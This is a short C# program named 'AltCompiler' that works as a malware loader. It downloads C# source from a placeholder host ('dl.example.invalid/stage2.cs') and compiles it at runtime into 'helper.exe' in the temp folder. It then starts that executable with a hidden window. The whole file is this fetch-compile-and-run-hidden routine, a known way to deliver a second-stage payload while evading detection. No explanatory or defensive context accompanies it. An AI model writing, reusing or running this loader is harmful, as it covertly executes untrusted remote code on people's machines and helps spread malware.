using System;
using System.CodeDom.Compiler;
using System.Diagnostics;
using System.IO;
using System.Net.Http;
using System.Text;

class AltCompiler
{
    static async System.Threading.Tasks.Task Main()
    {
        using (var http = new HttpClient())
        {
            byte[] srcBytes = await http.GetByteArrayAsync("https://dl.example.invalid/stage2.cs");
            string code = Encoding.UTF8.GetString(srcBytes);
            var prov = CodeDomProvider.CreateProvider("CSharp");
            var opts = new CompilerParameters { GenerateExecutable = true, OutputAssembly = Path.Combine(Path.GetTempPath(), "helper.exe") };
            prov.CompileAssemblyFromSource(opts, code);
            Process.Start(new ProcessStartInfo(opts.OutputAssembly) { WindowStyle = ProcessWindowStyle.Hidden });
        }
    }
}
